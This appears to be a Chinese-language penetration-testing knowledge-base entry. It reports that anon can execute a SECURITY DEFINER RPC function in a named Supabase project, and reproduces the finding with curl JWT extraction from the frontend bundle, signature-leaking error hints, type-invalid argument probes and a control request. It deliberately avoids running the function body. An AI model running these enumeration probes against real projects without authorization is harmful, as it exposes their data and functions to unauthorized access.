# Supabase `public.increment_token_update_fail_count` 未对 anon REVOKE EXECUTE：object 实参 400/22P02 判据

## 0. 一句话结论

Supabase 项目（ref `gmnlzlvbrzdymemmmjpy`）的 SECURITY DEFINER 函数

```text
public.increment_token_update_fail_count(p_max_fail, p_order_id, p_secret_hash)
```

**未对 `anon` 角色 REVOKE EXECUTE**。零账号、零 Cookie，仅带前端 bundle 里的公共 anon JWT（`apikey` + `Authorization: Bearer` 双头），投**不可转换的 JSON object 实参**：

```json
{"p_max_fail":{"$zz":1},"p_order_id":{"$zz":1},"p_secret_hash":{"$zz":1}}
```

→ **HTTP 400 / PostgreSQL `22P02`**（`invalid input syntax for type integer`），**不是 `42501`**。

同批次、同形态的 object 探针打在已 REVOKE 的 `broadcast_plan_line` 上返回 `403 42501`，构成对照组：PostgREST 的执行顺序是

```text
匹配签名(PGRST202) → 校验 EXECUTE(42501) → 参数类型转换(22P02/22P05) → 执行函数体
```

所以拿到 `22P02` 只能解释为 **anon 已通过 ACL 检查**；同时探针卡在参数绑定阶段，**函数体零执行、零写入、零行级变更**。

> 与既有条目的关系：本项目「anon JWT → RPC 函数级 EXECUTE 漏配」的通用打法、PGRST202 签名 oracle、42703 列名 oracle 见 **kb#27291 / kb#27680**；同项目 `update_card_balance` 的 NUL(22P05) 探针见 **kb#27760**；`process_bidirectional_reward` 见 **kb#27757**。本条是**另一个函数**（本函数）的独立命中，增量在于判据形态：**object 实参 → 22P02**（适用于已确认形参为 integer 的场景），以及「相同 object 探针在已 REVOKE 函数上停在 42501」的对照实证。

## 1. 前置条件

- 目标前端可达，从首页/登录页引用的 JS chunk **现取** anon JWT（随构建轮换，勿抄历史值）：

```bash
curl -sS --noproxy '*' "https://<ADMIN_HOST>/login" -o l.html
grep -oE '/_next/static/chunks/[^"]+\.js|/assets/[^"]+\.js' l.html | sort -u | head
curl -sS --noproxy '*' "https://<ADMIN_HOST><chunk>" -o app.js
grep -oE 'eyJ[A-Za-z0-9_.-]{100,}' app.js | sort -u | head
# 解 payload 应为：{"iss":"supabase","ref":"<REF>","role":"anon","exp":<远期>}
```

- **必须直连**：`curl --noproxy '*'`（python 用 `urllib` + `ProxyHandler({})`）。经 mitm 代理会 TLS `unexpected eof` 或拿到改写响应，是本类目标最常见的假阴性来源。
- `apikey` 与 `Authorization: Bearer` **两个头同时**带 anon JWT，`Content-Type: application/json`。
- 串行间隔 ≥2s，单函数 ≤3 发（避免 Supabase 边缘限流）。

```bash
SB=https://<REF>.supabase.co; ANON='<现取的 anon JWT>'
AH=(-H "apikey: $ANON" -H "Authorization: Bearer $ANON" -H 'Content-Type: application/json')
```

本实例：`<REF> = gmnlzlvbrzdymemmmjpy`，入口
`https://gmnlzlvbrzdymemmmjpy.supabase.co/rest/v1/rpc/increment_token_update_fail_count`。

## 2. 复现步骤（五段，第 3、4 步缺一不可）

### 步骤 0：基线——anon JWT 有效

```http
GET /auth/v1/settings HTTP/1.1
Host: <REF>.supabase.co
apikey: <ANON>
Authorization: Bearer <ANON>
```

`200` 即 key 有效。若 401，说明 key 取错/过期，后面的结论全部无效。

### 步骤 1：截断名 hint oracle（零执行，先确认函数存在）

```http
POST /rest/v1/rpc/increment_token_update_fail_coun HTTP/1.1
Host: <REF>.supabase.co
apikey: <ANON>
Authorization: Bearer <ANON>
Content-Type: application/json

{}
```

实测：

```json
HTTP 404
{"code":"PGRST202",
 "details":"Searched for the function public.increment_token_update_fail_coun without parameters...",
 "hint":"Perhaps you meant to call the function public.increment_token_update_fail_count"}
```

判读：`hint` 直接回吐真实函数名 ⇒ 该函数确实存在于 `public` schema。这一步**不进入函数体**，零执行。

### 步骤 2：错形参名逼出完整真实签名

```http
POST /rest/v1/rpc/increment_token_update_fail_count HTTP/1.1
...

{"p_order_id":{"$zz":1},"p_user_id":{"$zz":1}}
```

实测：

```json
HTTP 404
{"code":"PGRST202",
 "hint":"Perhaps you meant to call the function public.increment_token_update_fail_count(p_max_fail, p_order_id, p_secret_hash)",
 "message":"Could not find the function public.increment_token_update_fail_count(p_order_id, p_user_id) in the schema cache"}
```

判读：形参名为 `p_max_fail, p_order_id, p_secret_hash`。**必须补齐精确的三个形参名**——数量或名字不对一律 `PGRST202`，与权限无关。

### 步骤 3：核心判据——三个 object 实参 → 400 / 22P02

```http
POST /rest/v1/rpc/increment_token_update_fail_count HTTP/1.1
Host: <REF>.supabase.co
apikey: <ANON>
Authorization: Bearer <ANON>
Content-Type: application/json

{"p_max_fail":{"$zz":1},"p_order_id":{"$zz":1},"p_secret_hash":{"$zz":1}}
```

实测：

```json
HTTP 400
{"code":"22P02","details":null,"hint":null,
 "message":"invalid input syntax for type integer: \"{\"$zz\":1}\""}
```

判读：**没有 `42501`** ⇒ anon 通过了 EXECUTE 检查；`22P02` 来自 PostgreSQL 对第一个形参 `p_max_fail`（integer）的类型转换 ⇒ 已进入参数绑定；绑定失败 ⇒ **函数体永不执行，零写入**。

副作用：由于 PostgREST 按形参顺序绑定，`p_order_id` / `p_secret_hash` 的类型未被本条单独证实；但 `p_max_fail` 报 integer 已足够证明 ACL 已过。

### 步骤 4：对照组（最关键，不可省）——同形态 object 打已 REVOKE 函数

```http
POST /rest/v1/rpc/broadcast_plan_line HTTP/1.1
Host: <REF>.supabase.co
apikey: <ANON>
Authorization: Bearer <ANON>
Content-Type: application/json

{"p_plan_id":{"$zz":1}}
```

实测：

```json
HTTP 403
{"code":"42501","details":null,"hint":null,
 "message":"permission denied for function broadcast_plan_line"}
```

判读：**同一个 object 探针**在已 REVOKE 的函数上没有变成 `22P02`，而是被 ACL 先拦下 ⇒ 证明 PostgreSQL 的检查顺序是 **EXECUTE → 参数取值转换**。因此步骤 3 的 `22P02` 只可能是「已过 ACL」。

> 没有这一步，`22P02` 也可能被解释成「权限判定发生在转换之后」，整个结论会塌。先前对同一 `broadcast_plan_line` 用合法整数 `{"p_plan_id":0}` 亦返回 `401 42501`，交叉印证属函数级 REVOKE，不是请求格式问题。

### 步骤 5：确认无零参重载

```http
GET /rest/v1/rpc/increment_token_update_fail_count HTTP/1.1
apikey: <ANON>
Authorization: Bearer <ANON>
```

实测：

```json
HTTP 404
{"code":"PGRST202",
 "details":"Searched for the function public.increment_token_update_fail_count without parameters, but no matches were found in the schema cache",
 "hint":null}
```

判读：该函数**没有零参重载**，必须带三个形参 → 也解释了为什么单纯 `{}` 拿不到有效判据。

## 3. 判读表

| 观察 | 结论 |
|---|---|
| 400 `22P02`（PG 层，body 含 `invalid input syntax for type`）+ 同形态探针在已 REVOKE 函数上稳定 `42501` | **函数级 EXECUTE 漏配成立**（anon 已过 ACL，函数体未执行） |
| 400 `22P05`（`unsupported Unicode escape sequence`，NUL 探针） | 同上，且型无关（见 kb#27760） |
| 401 / 403 `42501` | 该函数已 REVOKE，漏洞不成立（正常阴性） |
| 404 `PGRST202` | 形参名/个数不对，或函数不存在；**不能**当权限结论 |
| 200 + 空 `[]` | 有 EXECUTE，但需另找可观测副作用才能升级结论 |
| 200 + 真实返回/新数据 | 有 EXECUTE 且函数体真实执行（最强） |

**常见误判**：
1. 把任何 400 都当 `22P02`。必须看 body 里的 `code` 与 `message` 是否来自 PostgreSQL（如 `invalid input syntax for type integer`）。若是网关/PostgREST 前置层的 400（`PGRST102` / `PGRST103` 等），不构成 ACL 证据。
2. 把 `404 PGRST202` 当成「函数不存在 ⇒ 安全」。它只说明签名不匹配，hint 往往同时泄出真实函数名与完整签名。

## 4. 判据选择：object(22P02) vs NUL(22P05)

| 探针 | 值形态 | 适用前提 | 结果码 |
|---|---|---|---|
| object 探针 | `{"$zz":1}` | **形参不是 json/jsonb**（否则 object 会被合法接收，可能真的进入函数体！） | `22P02` |
| NUL 探针 | `"\u0000"` | 型无关；`\u0000` 对 text/integer/numeric/uuid/timestamptz 乃至 jsonb 均非法 | `22P05` |

本条用的是 object 探针，且步骤 2/3 的错误信息已明示 `p_max_fail` 为 integer，故安全。**若不清楚形参类型，优先用 NUL 探针**（kb#27760），它是型无关且零写入的默认选择。

## 5. 边界（不超卖，也别越红线）

- 仅证到**函数级 EXECUTE** + 形参名 `p_max_fail / p_order_id / p_secret_hash`。
- 本次**未**携带任何可转换的 integer/text 实参，**函数体零执行、零写入、零行级变更**，未回读任何订单/账号数据。
- 该函数语义为「递增 token 更新失败计数」，业务上可能驱动订单锁定/重试限制；**对任意 p_order_id 的真实写影响未实测**，不得宣称「可使他人订单失败锁定/触发限流」。
- 未取得 `service_role`，未读取用户/订单/凭证数据。
- 定级 medium（函数级授权缺陷，暂无写影响证据）。升级到 high 需要可观测副作用，且应在自建可控订单上做，而不是猜别人的 `p_order_id`。

## 6. 失败原因排查

1. `curl: (35) TLS unexpected eof` / `000`：走了代理 → 加 `--noproxy '*'` 或 `ProxyHandler({})`。
2. `401` 且无 `42501`：anon JWT 取错/过期，先跑步骤 0。
3. `401/403 42501`：函数已 REVOKE —— 正常阴性，不是请求写错。
4. `404 PGRST202`：形参名不对（多一个/少一个/拼错）或函数确不存在；用步骤 1/2 的 hint 校正签名后再打。
5. `400` 但 code 不是 `22P02`/`22P05`：前置层在解析 JSON，不构成 ACL 证据；换 NUL 探针或检查 `Content-Type`。
6. 只带 `apikey` 不带 `Authorization`：部分实例回 401，按本文双头写法。
7. 高频连发被限流：串行 ≥2s，单函数 ≤3 发。

## 7. 复用要点

1. 拿到 anon JWT 后**先枚举/猜函数再枚举表**：函数级 EXECUTE 最容易被漏配，且 SECURITY DEFINER 函数常直接操作余额/订单/发卡/计数。
2. 每个候选函数做**三态判定**：`200`（漏配）/ `42501`（已 REVOKE）/ `404 PGRST202`（不存在或签名不符）。
3. 判断「有没有 EXECUTE」时优先用**不可转换实参探针**：NUL（22P05，型无关）或 object（22P02，需确认非 json/jsonb）。二者都**不执行函数体**，是最安全的取证入口。
4. **必须**配一条「同形态探针 → 42501」的对照，否则 22P02/22P05 的因果解释不成立。
5. 拿到 22P02/22P05 就可以停手写报告；不要为了凑「行级证据」去猜真实主键发合法实参——那是篡改，不是验证。